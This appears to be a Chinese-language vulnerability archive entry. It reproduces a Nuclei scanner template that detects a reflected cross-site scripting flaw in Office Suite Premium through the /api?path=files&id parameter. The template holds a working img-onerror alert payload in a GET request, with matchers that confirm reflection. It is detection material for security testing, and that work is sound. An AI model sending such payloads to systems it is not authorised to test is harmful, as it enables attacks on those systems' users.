---
title: 'office-suite-xss: Office Suite Premium < 10.9.1.42602 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: microsoft
product: Office Suite Premium
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/office-suite-xss.yaml
biupoc_url: https://poc.biu.life/ti/vIOQu3etqf-5OoX2izV4nQAZUOL3M04BtnnZFzgoiR1rY7d33n7sxlhusBilKomkekcrSSAJFIdTD10GZciBVpbl5TLug_tV6w17Rzel_0Css-bA7_xqF3hEaYE
references:
- https://packetstormsecurity.com/files/173143/Office-Suite-Premium-10.9.1.42602-Cross-Site-Scripting.html
- https://github.com/capture0x/My-Exploits
- https://cve.imfht.com/detail/CVE-2023-38617?lang=en
- https://vulmon.com/searchpage?q=Mobisystems%20Office%20Suite%2010.9.1.42602
- https://www.cvedetails.com/cve/CVE-2023-37601/
- https://cve.imfht.com/detail/CVE-2023-37600
---

# office-suite-xss: Office Suite Premium < 10.9.1.42602 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vIOQu3etqf-5OoX2izV4nQAZUOL3M04BtnnZFzgoiR1rY7d33n7sxlhusBilKomkekcrSSAJFIdTD10GZciBVpbl5TLug_tV6w17Rzel_0Css-bA7_xqF3hEaYE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Office Suite Premium
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Office Suite is suffering from an XSS vulnerability in the following parameter /api?path=files&id. Attackers often initiate an XSS attack by sending a malicious link to a user and enticing the user to click it.

## PoC

```yaml
id: office-suite-xss

info:
  name: Office Suite Premium < 10.9.1.42602 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Office Suite is suffering from an XSS vulnerability in the following parameter /api?path=files&id. Attackers often initiate an XSS attack by sending a malicious link to a user and enticing the user to click it.
  reference:
    - https://www.exploitalert.com/view-details.html?id=39632
  metadata:
    verified: true
    max-request: 1
  tags: xss,office,suite,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api?path=files&id=dfsse%3Cimg%20src%3da%20onerror%3dalert(document.domain)%3Ez1668cyj2pi&revision=%22%22&type=%22thumb%22&command=url&expires=1687785968527"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains_all(body, "<img src=a onerror=alert(document.domain)>", "\"payload\":")'
        condition: and
# digest: 4a0a00473045022100e9441e1d5b380d8e370e7a0fc60734eab9dafb3f8e58b1f0ec9990aa8095042f02202150936ac8392a9f74ed72bfe4cd28e9493d66069ce851bdc79297706ec747c5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_office-suite-xss-office-suite-premium-10-9-1-42602-cross-site-scripting.yaml`](../../pocs/2025/2025_office-suite-xss-office-suite-premium-10-9-1-42602-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/office-suite-xss.yaml
- https://packetstormsecurity.com/files/173143/Office-Suite-Premium-10.9.1.42602-Cross-Site-Scripting.html
- https://github.com/capture0x/My-Exploits
- https://cve.imfht.com/detail/CVE-2023-38617?lang=en
- https://vulmon.com/searchpage?q=Mobisystems%20Office%20Suite%2010.9.1.42602
- https://www.cvedetails.com/cve/CVE-2023-37601/
- https://cve.imfht.com/detail/CVE-2023-37600
